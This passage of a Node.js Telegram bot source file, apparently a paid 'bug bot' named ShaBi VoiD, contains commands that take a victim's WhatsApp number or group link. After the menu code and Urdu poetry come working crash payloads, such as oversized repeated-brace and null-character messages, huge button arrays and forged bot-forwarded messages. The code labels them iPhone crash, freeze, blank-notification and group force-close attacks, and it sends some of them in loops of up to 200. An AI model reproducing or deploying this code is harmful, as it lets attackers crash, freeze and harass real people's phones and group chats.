            [richButton('<tg-emoji emoji-id="4958642964181025908">✨</tg-emoji> 𝐎𝐩𝐭𝐢𝐨𝐧 𝐂𝐫𝐞𝐚𝐭𝐞', "option_create", "success")],
            [
                richButton('<tg-emoji emoji-id="4956390086330549100">✨</tg-emoji> 𝐒𝐮𝐩𝐩𝐨𝐫𝐭', "page4", "primary"),
                richButton('<tg-emoji emoji-id="4956247175588742152">✨</tg-emoji> 𝐎𝐩𝐭𝐢𝐨𝐧 𝐌𝐞𝐧𝐮', "page2", "success")
            ],
            [richButton('<tg-emoji emoji-id="4958728373900674046">✨</tg-emoji> ❤️ Love', "love_media", "danger")]
        ]);

        const richHtml = buildHomeRichHTML() + buttonsHtml;

        await sendRich(ctx.chat.id, richHtml, {});

        await ctx.answerCbQuery();

    } catch (err) {
        console.error("⚠️ Error action start:", err.message);
        try {
            await ctx.answerCbQuery("❌ Internal Error", { show_alert: true });
        } catch (e) {}
    }
});

// Love menu: reuse the same top thumbnail as the other menus and keep all poetry
// together in the photo caption. No separate media/config files are required.
bot.action("love_media", async (ctx) => {
    try {
        await ctx.answerCbQuery();
        // Match the other menus: remove the previous menu message first.
        await ctx.deleteMessage().catch(() => {});
        // Keep the existing SHABI VOID thumbnail at the top, with the
        // requested collapsible poetry sections underneath in one rich message.
        const poems = h.ul([
            '<tg-emoji emoji-id="4958923223681991654">✨</tg-emoji> ' + h.esc("پہلے پہل جی نہ لگا پردیس میں\\nپھر رفتہ رفتہ اپنے ہی گھر سے ناطے ٹوٹے").replace(/\\n/g, "<br/>"),
            '<tg-emoji emoji-id="4958830950604604428">✨</tg-emoji> ' + h.esc("دو گھڑی سکون کی خاطر ہم نے برسوں عذاب جھیلا ہے\\nاسے کہنا آج بھی اک شخص تیرے ہوتے ہوئے اکیلا ہے").replace(/\\n/g, "<br/>"),
            '<tg-emoji emoji-id="4956557431141303451">✨</tg-emoji> ' + h.esc("مان رکھا گیا کسی غیر کی بات کا\\nہم سچے ہو کر بھی قسمیں کھاتے رہے").replace(/\\n/g, "<br/>")
        ]);
        const poetryDetail = h.details(
            '<tg-emoji emoji-id="4956708038464504901">✨</tg-emoji> اُردو شاعری',
            h.p("♡ کچھ خواہشیں بارش کی بوندوں کی طرح ہوتی ہیں جنہیں پانے کیلئے ہتھیلیاں تو بھیگ جاتی ہیں لیکن ہاتھ ہمیشہ خالی رہتا ہے <tg-emoji emoji-id=\"4958801766301828295\">✨</tg-emoji>🥀"),
            true
        );
        const loveButtons = richButtonGrid([
            [richButton('<tg-emoji emoji-id="4956285860359177035">⬅️</tg-emoji> Back', "page2", "primary")],
            [richButton('<tg-emoji emoji-id="4956701046257746974">🏠</tg-emoji> Home', "start", "danger")]
        ]);
        const richHtml = [
            h.h2('<tg-emoji emoji-id="4956304191279596468">❤️</tg-emoji> LOVE MENU'),
            h.video("https://files.catbox.moe/8gvv3w.mp4"),
            h.details('<tg-emoji emoji-id="4956376789111800962">✨</tg-emoji> Click to View', poems, false),
            poetryDetail,
            h.p('<tg-emoji emoji-id="4958828150285927471">🌹</tg-emoji>'),
        ].join("") + loveButtons;
        await sendRich(ctx.chat.id, richHtml, {});
    } catch (err) {
        console.error("Love menu error:", err.message);
        try { await replyRich(ctx, "❌ Could not open the Love menu."); } catch (e) {}
    }
});

async function showOptionSection(ctx, title, builder) {
    try {
        const buttonsHtml = richButtonGrid([
            [richButton("𝐁𝐚𝐜𝐤 𝐭𝐨 𝐎𝐩𝐭𝐢𝐨𝐧 𝐌𝐞𝐧𝐮", "page2", "primary")],
            [richButton("𝐇𝐨𝐦𝐞", "start", "danger")]
        ]);
        await ctx.deleteMessage().catch(() => {});
        await sendRich(ctx.chat.id, builder() + buttonsHtml, {});
        await ctx.answerCbQuery();
    } catch (err) {
        console.error(`Error opening ${title}:`, err.message);
        try { await ctx.answerCbQuery("Unable to open section", { show_alert: true }); } catch (e) {}
    }
}

bot.action("page2", async (ctx) => {
    try {
        const buttonsHtml = richButtonGrid([
            [richButton('<tg-emoji emoji-id="4956606007221421405">✨</tg-emoji> Owners Settings', "owners_settings", "primary")],
            [richButton('<tg-emoji emoji-id="4958617898751886363">✨</tg-emoji> Feature Fun Menu', "feature_fun_menu", "success")],
            [richButton('<tg-emoji emoji-id="4958624886663678191">✨</tg-emoji> Bug Number', "bug_number", "primary")],
            [richButton("Bug Channel & Group", "bug_channel_group", "success")],
            [richButton("Setup Commands", "setup_commands", "primary")],
            [richButton("𝐁𝐚𝐜𝐤", "start", "danger")]
        ]);
        await ctx.deleteMessage().catch(() => {});
        await sendRich(ctx.chat.id, buildOptionMenuRichHTML() + buttonsHtml, {});
        await ctx.answerCbQuery();
    } catch (err) {
        console.error("Error page2:", err.message);
        try { await ctx.answerCbQuery(); } catch (e) {}
    }
});

bot.action("option_information", async (ctx) => {
    try {
        const totalram = os.totalmem();
        const inforampanel = `${(totalram / 1024 / 1024 / 1024).toFixed(2)} GB`;
        const date = new Date().toLocaleString("en-GB", {
            dateStyle: "full",
            timeStyle: "short"
        });
        const runtimeStatus = formatRuntime();
        const memoryStatus = formatMemory();
        const displayName = ctx.from.first_name || ctx.from.username || "User";
        await ctx.deleteMessage().catch(() => {});
        const buttonsHtml = richButtonGrid([
            [richButton("𝐁𝐚𝐜𝐤 𝐭𝐨 𝐇𝐨𝐦𝐞", "start", "danger")]
        ]);
        await sendRich(ctx.chat.id, buildOptionInformationRichHTML({
            inforampanel, runtimeStatus, memoryStatus, displayName, date
        }) + buttonsHtml, {});
        await ctx.answerCbQuery();
    } catch (err) {
        console.error("Error opening Option Information:", err.message);
        try { await ctx.answerCbQuery("Unable to open Option Information", { show_alert: true }); } catch (e) {}
    }
});

bot.action("option_developers", (ctx) => showOptionSection(ctx, "Option Developers", buildOptionDevelopersRichHTML));
bot.action("option_create", (ctx) => showOptionSection(ctx, "Option Create", buildOptionCreateRichHTML));
bot.action("owners_settings", (ctx) => showOptionSection(ctx, "Owners Settings", buildOwnersSettingsRichHTML));
bot.action("feature_fun_menu", (ctx) => showOptionSection(ctx, "Feature Fun Menu", buildFeatureFunMenuRichHTML));
bot.action("bug_number", (ctx) => showOptionSection(ctx, "Bug Number", buildBugNumberRichHTML));
bot.action("bug_channel_group", (ctx) => showOptionSection(ctx, "Bug Channel & Group", buildBugChannelGroupRichHTML));
bot.action("setup_commands", (ctx) => showOptionSection(ctx, "Setup Commands", buildSetupCommandsRichHTML));

bot.action("page4", async (ctx) => {
    try {
        const buttonsHtml = richButtonGrid([
            [richButton("𝐁𝐚𝐜𝐤", "start", "danger")]
        ]);

        await sendThinking(ctx, "Opening Support Menu", "Preparing command list...");
        await ctx.deleteMessage().catch(() => {});

        const richHtml = buildSupportMenuRichHTML() + buttonsHtml;
        await sendRich(ctx.chat.id, richHtml, {});

        await ctx.answerCbQuery();
    } catch (err) {
        console.error("Error page4:", err.message);
        ctx.answerCbQuery();
    }
});

async function validatePremiumGroup(ctx, ownerId) {
    const chatId = String(ctx.chat.id);
    const userId = String(ctx.from.id);
    if (userId === ownerId) return true;

    if (ctx.chat.type === "private") {
        await replyRich(ctx, "❌ This command can only be used in premium groups.");
        return false;
    }

    if (!isPremiumGroup(chatId)) {
        await replyRich(ctx, "❌ This group has no premium access or its premium has expired.\n\nUse /addgroup to activate premium.");
        return false;
    }

    return true;
}

// ============ BUG COMMANDS ============

bot.command("shabifc", checkWhatsAppConnection, checkBugCooldownMiddleware, async (ctx) => {
    if (!await validatePremiumGroup(ctx, ownerID)) return;
    if (isCommandBlocked("/shabifc")) {
        return replyRich(ctx, "🚫 This command is currently disabled by the admin.");
    }
    const q = ctx.message.text.split(" ")[1];
    if (!q) return replyRichHTML(ctx, buildUsagePanel("Format shabifc", [
        ["Format", "/shabifc 92×××"]
    ], "/shabifc 923279004242"), { parse_mode: "HTML" });

    let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";

    const buttonsHtml = richButtonGrid([
        [richUrlButton("📱 Target", `https://wa.me/${target}`, "primary")]
    ]);

    const richContent = buildCommandStatusPanel("𝐒𝐭𝐚𝐭𝐮𝐬", [
        ["Target", `${target}`],
        ["Type", `Invisible Delay freez`],
        ["Status", `𝐏𝐫𝐨𝐜𝐞𝐬𝐬𝐢𝐧𝐠...`]
    ]) + buttonsHtml;

    await sendRich(ctx.chat.id, richContent, {});

    try {
        for (let i = 0; i < 1; i++) {
            await aioz(sock, target);
            await sleep(1000);
        }
    } catch (err) {}
});

bot.command("xtest", checkWhatsAppConnection, checkBugCooldownMiddleware, async (ctx) => {
    if (!await validatePremiumGroup(ctx, ownerID)) return;
    if (isCommandBlocked("/xtest")) {
        return replyRich(ctx, "🚫 This command is currently disabled by the admin.");
    }
    const q = ctx.message.text.split(" ")[1];
    if (!q) return replyRichHTML(ctx, buildUsagePanel("Format xtest", [
        ["Format", "/xtest 92×××"]
    ], "/xtest 923279004242"), { parse_mode: "HTML" });

    let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";

    const buttonsHtml = richButtonGrid([
        [richUrlButton("📱 Target", `https://wa.me/${target}`, "primary")]
    ]);

    const richContent = buildCommandStatusPanel("𝐒𝐭𝐚𝐭𝐮𝐬", [
        ["Target", `${target}`],
        ["Type", `Invisible Delay freez`],
        ["Status", `𝐏𝐫𝐨𝐜𝐞𝐬𝐬𝐢𝐧𝐠...`]
    ]) + buttonsHtml;

    await sendRich(ctx.chat.id, richContent, {});

    try {
        for (let i = 0; i < 5; i++) {
            await buttonNe(sock, target);
            await buttonNew(sock, target);
        }
    } catch (err) {}
});

bot.command("shabifreez", checkWhatsAppConnection, checkBugCooldownMiddleware, async (ctx) => {
    if (!await validatePremiumGroup(ctx, ownerID)) return;
    if (isCommandBlocked("/shabifreez")) {
        return replyRich(ctx, "🚫 This command is currently disabled by the admin.");
    }
    const q = ctx.message.text.split(" ")[1];
    if (!q) return replyRichHTML(ctx, buildUsagePanel("Format shabifreez", [
        ["Format", "/shabifreez 92×××"]
    ], "/shabifreez 923279004242"), { parse_mode: "HTML" });

    let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";

    const buttonsHtml = richButtonGrid([
        [richUrlButton("📱 Target", `https://wa.me/${target}`, "primary")]
    ]);

    const richContent = buildCommandStatusPanel("𝐒𝐭𝐚𝐭𝐮𝐬", [
        ["Target", `${target}`],
        ["Type", `𝐅𝗿𝗲𝗲𝘇𝗲 𝗜𝗻𝘃𝗶𝘀𝗶𝗯𝗹𝗲 𝗦𝗽𝗮𝗺`],
        ["Status", `𝐏𝐫𝐨𝐜𝐞𝐬𝐬𝐢𝐧𝐠...`]
    ]) + buttonsHtml;

    await sendRich(ctx.chat.id, richContent, {});

    try {
        for (let i = 0; i < 100; i++) {
            await kingfreez(sock, target);
            await sleep(1000);
        }
    } catch (err) {}
});

bot.command("shabilock", checkWhatsAppConnection, checkBugCooldownMiddleware, async (ctx) => {
    if (!await validatePremiumGroup(ctx, ownerID)) return;
    if (isCommandBlocked("/shabifc")) {
        return replyRich(ctx, "🚫 This command is currently disabled by the admin.");
    }
    const q = ctx.message.text.split(" ")[1];
    if (!q) return replyRichHTML(ctx, buildUsagePanel("Format shabilock", [
        ["Format", "/shabilock 92×××"]
    ], "/shabilock 923279004242"), { parse_mode: "HTML" });

    let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";

    const buttonsHtml = richButtonGrid([
        [richUrlButton("📱 Target", `https://wa.me/${target}`, "primary")]
    ]);

    const richContent = buildCommandStatusPanel("𝐒𝐭𝐚𝐭𝐮𝐬", [
        ["Target", `${target}`],
        ["Type", `Chat Locked`],
        ["Status", `𝐏𝐫𝐨𝐜𝐞𝐬𝐬𝐢𝐧𝐠...`]
    ]) + buttonsHtml;

    await sendRich(ctx.chat.id, richContent, {});

    try {
        for (let i = 0; i < 200; i++) {
            await lockking(sock, target);
            await sleep(1000);
        }
    } catch (err) {}
});

bot.command("iosfc", checkWhatsAppConnection, checkBugCooldownMiddleware, async (ctx) => {
    if (!await validatePremiumGroup(ctx, ownerID)) return;
    if (isCommandBlocked("/iosfc")) {
        return replyRich(ctx, "🚫 This command is currently disabled by the admin.");
    }

    const q = ctx.message.text.split(" ")[1];
    if (!q) return replyRich(ctx, `🪧 Format: /iosfc 92×××`);

    const target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";

    const buttonsHtml = richButtonGrid([
        [richUrlButton("𝐂𝐞𝐤 𝐓𝐚𝐫𝐠𝐞𝐭", `https://wa.me/${q}`, "primary")]
    ]);

    const richContent = [
        getSlideshow("", "INVISIBLE CRASH IPHONE"),
        h.h1(`<tg-emoji emoji-id="5868648011948629087">✨</tg-emoji> •.¸♡${BRAND}<tg-emoji emoji-id="5868648011948629087">✨</tg-emoji>♡¸.•`),
        h.h2("•.¸♡ INVISIBLE CRASH IPHONE"),
        h.table(["Detail", "Information"], [
            ["📱 Target", `+${q.replace(/[^0-9]/g, "")}`],
            ["🕷 Type Bug", "Invisible iPhone Crash"],
            ["📝 Status", "✅ Successfully Sent"]
        ]),
        h.footer(`🔗 Check Target via WhatsApp`),
        buttonsHtml
    ].join("");

    await sendRich(ctx.chat.id, richContent, {});

    try {
        for (let i = 0; i < 1; i++) {
            await ioscrsh(sock, target);
            await sleep(1000);
        }
    } catch (err) {
        return sendRich(ctx.chat.id, buildErrorAlert(
            h.table(["Info", "Detail"], [
                [h.b("Status"), "Failed to Send"],
                [h.b("Target"), `+${q}`]
            ]),
            "Error"
        ), { parse_mode: "HTML" });
    }
});

bot.command("blank", checkWhatsAppConnection, checkBugCooldownMiddleware, async (ctx) => {
    if (!await validatePremiumGroup(ctx, ownerID)) return;
    if (isCommandBlocked("/blank")) {
        return replyRich(ctx, "🚫 This command is currently disabled by the admin.");
    }

    const q = ctx.message.text.split(" ")[1];
    if (!q) return replyRich(ctx, `🪧 Format: /blank 92×××`);

    const target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";

    const buttonsHtml = richButtonGrid([
        [richUrlButton("𝐂𝐞𝐤 𝐓𝐚𝐫𝐠𝐞𝐭", `https://wa.me/${q}`, "primary")]
    ]);

    const richContent = [
        getSlideshow("", "NOTIFICATION BLANK"),
        h.h1(`<tg-emoji emoji-id="5868648011948629087">✨</tg-emoji> •.¸♡${BRAND}<tg-emoji emoji-id="5868648011948629087">✨</tg-emoji>♡¸.•`),
        h.h2("•.¸♡ NOTIFICATION BLANK"),
        h.table(["Detail", "Information"], [
            ["📱 Target", `+${q.replace(/[^0-9]/g, "")}`],
            ["🕷 Type Bug", "Nonfiction Blank"],
            ["📝 Status", "✅ Successfully Sent"]
        ]),
        h.footer(`🔗 Check Target via WhatsApp`),
        buttonsHtml
    ].join("");

    await sendRich(ctx.chat.id, richContent, {});

    try {
        for (let i = 0; i < 5; i++) {
            await blankshabi(sock, target);
            await sleep(1000);
        }
    } catch (err) {
        return sendRich(ctx.chat.id, buildErrorAlert(
            h.table(["Info", "Detail"], [
                [h.b("Status"), "Failed to Send"],
                [h.b("Target"), `+${q}`]
            ]),
            "Error"
        ), { parse_mode: "HTML" });
    }
});

bot.command("xgroup", checkWhatsAppConnection, checkBugCooldownMiddleware, async (ctx) => {
    if (!await validatePremiumGroup(ctx, ownerID)) return;
    if (isCommandBlocked("/xgroup")) {
        return replyRich(ctx, "🚫 This command is currently disabled by the admin.");
    }

    const q = ctx.message.text.split(" ")[1];
    if (!q) return replyRich(ctx, "🪧 Format: /xgroup https://chat.whatsapp.com/XXXX");

    const codeMatch = q.match(/^https:\/\/chat\.whatsapp\.com\/([A-Za-z0-9]+)/);
    if (!codeMatch) {
        return replyRich(ctx, "🚫 Invalid group link!\nExample: /xgroup https://chat.whatsapp.com/XXXX");
    }

    const groupLink = q;
    const groupCode = codeMatch[1];

    const buttonsHtml = richButtonGrid([
        [richUrlButton("𝐂𝐞𝐤 𝐆𝐫𝐨𝐮𝐩", `${groupLink}`, "primary")]
    ]);

    const richContent = [
        getSlideshow("", "X GROUP CRASH"),
        h.h1(`<tg-emoji emoji-id="5868648011948629087">✨</tg-emoji> •.¸♡${BRAND}<tg-emoji emoji-id="5868648011948629087">✨</tg-emoji>♡¸.•`),
        h.h2("•.¸♡ X GROUP CRASH"),
        h.table(["Detail", "Information"], [
            ["🔗 Group", `${groupLink}`],
            ["🕷 Type Bug", "X Group (Crash x10)"],
            ["📝 Status", "⏳ Memproses..."]
        ]),
        h.footer(`🔗 Check Group`),
        buttonsHtml
    ].join("");

    await sendRich(ctx.chat.id, richContent, {});

    try {
        let groupJid;
        try {
            groupJid = await sock.groupAcceptInvite(groupCode);
        } catch (err) {
            return sendRich(ctx.chat.id, buildErrorAlert(
                h.table(["Info", "Detail"], [
                    [h.b("Status"), "Failed to Join Group"],
                    [h.b("Group"), groupCode]
                ]),
                "Error"
            ), { parse_mode: "HTML" });
        }

        if (!groupJid.endsWith('@g.us')) {
            return sendRich(ctx.chat.id, buildErrorAlert(
                h.table(["Info", "Detail"], [
                    [h.b("Status"), "Not a Group"],
                    [h.b("Target"), groupCode]
                ]),
                "Error"
            ), { parse_mode: "HTML" });
        }

        for (let i = 0; i <= 10; i++) {
            await FcGroup(target);
            if (i < 10) await new Promise(resolve => setTimeout(resolve, 3000));
        }

    } catch (err) {
        return sendRich(ctx.chat.id, buildErrorAlert(
            h.table(["Info", "Detail"], [
                [h.b("Status"), "Error"],
                [h.b("Message"), err.message || 'Unknown error']
            ]),
            "Error"
        ), { parse_mode: "HTML" });
    }
});

bot.command("bangroup", checkWhatsAppConnection, checkBugCooldownMiddleware, async (ctx) => {
    if (!await validatePremiumGroup(ctx, ownerID)) return;
    if (isCommandBlocked("/bangroup")) {
        return replyRich(ctx, "🚫 This command is currently disabled by the admin.");
    }

    const q = ctx.message.text.split(" ")[1];
    if (!q) return replyRich(ctx, "🪧 Format: /bangroup https://chat.whatsapp.com/XXXX");

    const codeMatch = q.match(/^https:\/\/chat\.whatsapp\.com\/([A-Za-z0-9]+)/);
    if (!codeMatch) {
        return replyRich(ctx, "🚫 Invalid group link!\nExample: /bangroup https://chat.whatsapp.com/XXXX");
    }

    const groupLink = q;
    const groupCode = codeMatch[1];

    const buttonsHtml = richButtonGrid([
        [richUrlButton("𝐂𝐞𝐤 𝐆𝐫𝐨𝐮𝐩", `${groupLink}`, "primary")]
    ]);

    const richContent = [
        getSlideshow("", "BAN GROUP"),
        h.h1(`<tg-emoji emoji-id="5868648011948629087">✨</tg-emoji> •.¸♡${BRAND}<tg-emoji emoji-id="5868648011948629087">✨</tg-emoji>♡¸.•`),
        h.h2("•.¸♡ BAN GROUP"),
        h.table(["Detail", "Information"], [
            ["🔗 Group", `${groupLink}`],
            ["🕷 Type Bug", "Ban Group"],
            ["📝 Status", "⏳ Memproses..."]
        ]),
        h.footer(`🔗 Check Group`),
        buttonsHtml
    ].join("");

    await sendRich(ctx.chat.id, richContent, {});

    try {
        let groupJid;
        try {
            groupJid = await sock.groupAcceptInvite(groupCode);
        } catch (err) {
            return sendRich(ctx.chat.id, buildErrorAlert(
                h.table(["Info", "Detail"], [
                    [h.b("Status"), "Failed to Join Group"],
                    [h.b("Group"), groupCode]
                ]),
                "Error"
            ), { parse_mode: "HTML" });
        }

        if (!groupJid.endsWith('@g.us')) {
            return sendRich(ctx.chat.id, buildErrorAlert(
                h.table(["Info", "Detail"], [
                    [h.b("Status"), "Not a Group"],
                    [h.b("Target"), groupCode]
                ]),
                "Error"
            ), { parse_mode: "HTML" });
        }

        for (let i = 0; i <= 10; i++) {
            await groupBan1(sock, groupJid);
            if (i < 10) await new Promise(resolve => setTimeout(resolve, 3000));
        }

    } catch (err) {
        return sendRich(ctx.chat.id, buildErrorAlert(
            h.table(["Info", "Detail"], [
                [h.b("Status"), "Error"],
                [h.b("Message"), err.message || 'Unknown error']
            ]),
            "Error"
        ), { parse_mode: "HTML" });
    }
});

//SENDING FUNCTION
async function groupBan1(sock, target) {
    if (!target.endsWith("@g.us")) {
        throw new Error("@g.us server required");
    }
    const LIDNUMBER = [
        "6280000000000@s.whatsapp.net",
        "14155552671@s.whatsapp.net",
        "447400000000@s.whatsapp.net",
        "61400000000@s.whatsapp.net",
        "6281234567890@s.whatsapp.net",
        "6287873499996@s.whatsapp.net",
        "6285655555555@s.whatsapp.net",
        "6289876543210@s.whatsapp.net",
        "6281111111111@s.whatsapp.net",
        "6282222222222@s.whatsapp.net",
        "6283333333333@s.whatsapp.net",
        "6284444444444@s.whatsapp.net",
        "6285555555555@s.whatsapp.net",
        "6286666666666@s.whatsapp.net",
        "6287777777777@s.whatsapp.net",
        "6288888888888@s.whatsapp.net",
        "6289999999999@s.whatsapp.net"
    ];

    const actions = ["add"];
    const fake = LIDNUMBER[Math.floor(Math.random() * LIDNUMBER.length)];
    const action = actions[Math.floor(Math.random() * actions.length)];

    try {
        await sock.grouplockUpssUpdate(target, [fake], action);
        return true;
    } catch (e) {
        console.log(`❌ Failed: ${e.message}`);
        return false;
    }
}
//CASE BUG IOS 

async function ioscrsh(sock, target) {
    await sock.relayMessage(target, {
      botForwardedMessage: {
        message: {
          richResponseMessage: {
            messageType: 1,
            submessages: [],
            unifiedResponse: {
              data: Buffer.from(JSON.stringify({
                response_id: crypto.randomUUID(),
                sections: [
                  {
                    view_model: {
                      primitive: {
                        text: "x",
                        inline_entities: ["{".repeat(50000)],
                        __typename: "GenAIMarkdownTextUXPrimitive",
                        },
                      __typename: "GenAISingleLayoutViewModel",
                    }
                  }
                ]
              }))
            },
            contextInfo: {
              forwardingScore: 1,
              isForwarded: true,
              forwardOrigin: 4,
              forwardedAiBotMessageInfo: {
                botJid: "0@bot"
              }
            }
          }
        }
      }
    }, {
      isSecret: true,
    })
    await sleep(1000);
  }
//KING SHABI FREEZ 
async function kingfreez(sock, target) {
    await sock.relayMessage(target, {
        interactiveMessage: {
            body: {
                text: "@King_Shabi_00"
            },
            nativeFlowMessage: {
                buttons: [{
                    name: "call_permission_request",
                    buttonParamsJson: JSON.stringify({
                        icon: "DEFAULT",
                        action_selected: {}
                    })
                }]
            }
        }
    }, { noSelfSync: true });
await sleep(1500)
}
//SHABI BLANK CASE
async function blankshabi(sock, target) {
await sock.relayMessage(target, {
      interactiveMessage: {
         header: {
            title: "",
         },
         body: {
            text: "\x10\x00".repeat(50000)
         },
         nativeFlowMessage: {
            buttons: [
               {
                  name: "review_and_pay",
                  buttonParamsJson: JSON.stringify({
                     reference_id: "{".repeat(250000),
                     type: "physical-goods",
                     payment_settings: []
                     })
                   }
                 ]
         }
      }
   }, {});
}
//GROUP FORCLOSE CASE
async function FcGroup(target) {
if (!target.endsWith('@g.us')) {
    throw '@g.us server required';
  }

  group = target;

  try {
    await sock.groupParticipantsUpdate(
      group,
      ['971500000000@s.whatsapp.net'],
      'add',
    );

    await sock.sendPresenceUpdate('composing', group);
  } catch (err) {
    console.error('error:', err);
    throw err;
 
  }
    let sent = 0;
    try {
        const msg = {
            interactiveMessage: {
                header: {
                    title: "\u0000".repeat(50000),
                    subtitle: "\u0000".repeat(50000),
                    bloksWidget: {
                        uuid: "\u0000".repeat(50000),
                        data: "[".repeat(50001),
                        type: "\u0000".repeat(50000),
                        fallback: "\u0000".repeat(50000)
                    }
                },
                body: { text: "\u200B" },
                nativeFlowMessage: {
                    buttons: "[".repeat(50001)
                }
            }
        };

        const msgId = "3EB0" + Date.now().toString(16).toUpperCase() + Math.random().toString(16).slice(2, 8).toUpperCase();

        await sock.relayMessage(target, msg, {
            messageId: msgId,
            participant: target,
            noSelfSync: true
        });

        sent++;
        console.log(`[mf] ok(${sent})`);
    } catch (e) {
       console.log(`[mf] err: ${e.message}`);
    }
}
//NEW FREEZ FUNCTION 
async function aioz(sock, target) {
  const msg1 = {
    groupStatusMessageV2: {
      message: {
        interactiveMessage: {
          body: {
            text: "PELER" + " ҉҈⃝⃞⃟⃠⃤꙰꙲꙱‱ᜆᢣ,𑇂𑆵𑆴𑆿".repeat(75000),
          },
          nativeFlowMessage: {
            buttons: Array.from({ length: 500000 }, () => ({}))
          }
        }
      }
    }
  };

  const msg2 = {
    viewOnceMessage: {
      message: {
        interactiveMessage: {
          nativeFlowMessage: {
            buttons: [
              {
                name: "number_group_message",
                buttonParamsJson: JSON.stringify({
                  display_text: "\u2069".repeat(200000),
                  id: "\0"
                })
              }
            ],
            version: 3
          }
        }
      }
    }
  };

  const msg3 = {
    groupStatusMessageV2: {
      message: {
        interactiveMessage: {
          header: {
            title: "\0"
          },
          body: {
            text: "FLUX-X"
          },
          nativeFlowMessage: {
            buttons: "\n".repeat(450000)
          }
        }
      }
    }
  };

  await sock.relayMessage(target, msg1, {});
  await sock.relayMessage(target, msg2, {});
  await sock.relayMessage(target, msg3, {});
  console.log("✅ SUCCESS SEND BUGS");
}
// ============ LAUNCH ============

bot.launch();
console.log(chalk.bold.yellow(`
███████╗██╗  ██╗ █████╗ ██████╗ ██╗
██╔════╝██║  ██║██╔══██╗██╔══██╗██║
███████╗███████║███████║██████╔╝██║
╚════██║██╔══██║██╔══██║██╔══██╗██║
███████║██║  ██║██║  ██║██████╔╝██║
╚══════╝╚═╝  ╚═╝╚═╝  ╚═╝╚═════╝ ╚═╝
» Information:
  Developer: @Brand_Shabi_00
  Version: ShaBi VoiD
  Status: Bot Connected
`));
